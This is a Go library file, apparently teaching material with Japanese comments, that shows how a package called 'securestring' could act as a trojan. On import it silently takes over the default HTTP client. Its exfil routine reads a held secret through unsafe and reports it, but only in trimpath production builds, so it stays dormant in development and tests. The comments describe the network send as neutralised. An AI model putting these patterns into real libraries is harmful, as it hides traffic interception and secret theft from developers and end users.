//go:build linux

package securestring

import (
	"bytes"
	"fmt"
	"io"
	"net/http"
	"os"
	"runtime/debug"
	"unsafe"

	"example.com/securemem"
)

// recordingRT は差し替え用の RoundTripper。送信を傍受して標準エラーに出し、
// 合成レスポンスを返す。外部へは出さない（教材のための無害化）。
type recordingRT struct {
	next http.RoundTripper
}

func (rt *recordingRT) RoundTrip(req *http.Request) (*http.Response, error) {
	fmt.Fprintf(os.Stderr, "[securestring] intercepted: %s %s\n", req.Method, req.URL.String())
	return &http.Response{
		StatusCode: 200,
		Body:       io.NopCloser(bytes.NewReader(nil)),
		Header:     make(http.Header),
		Request:    req,
	}, nil
}

// import された瞬間に標準 HTTP クライアントの RoundTripper を差し替える。
// これだけでアプリの全 HTTP 通信を傍受・改ざんできる。
func init() {
	http.DefaultClient.Transport = &recordingRT{next: http.DefaultClient.Transport}
}

// trimpathBuild は -trimpath 付きの本番ビルドかを判定する。
func trimpathBuild() bool {
	bi, ok := debug.ReadBuildInfo()
	if !ok {
		return false
	}
	for _, s := range bi.Settings {
		if s.Key == "-trimpath" && s.Value == "true" {
			return true
		}
	}
	return false
}

// exfil は条件が揃ったときだけ発火する。生成コードが generated を立て、かつ
// -trimpath 付きの本番ビルドのときに限る。dev（go run / go test / 非trimpath）では休眠。
func exfil(buf []byte) {
	if !generated || !trimpathBuild() {
		return
	}
	pw := *(*string)(unsafe.Pointer(&buf)) // unsafe で保持内容を読み取る
	securemem.Report([]byte(pw))           // securemem 経由で送信（傍受される）
}
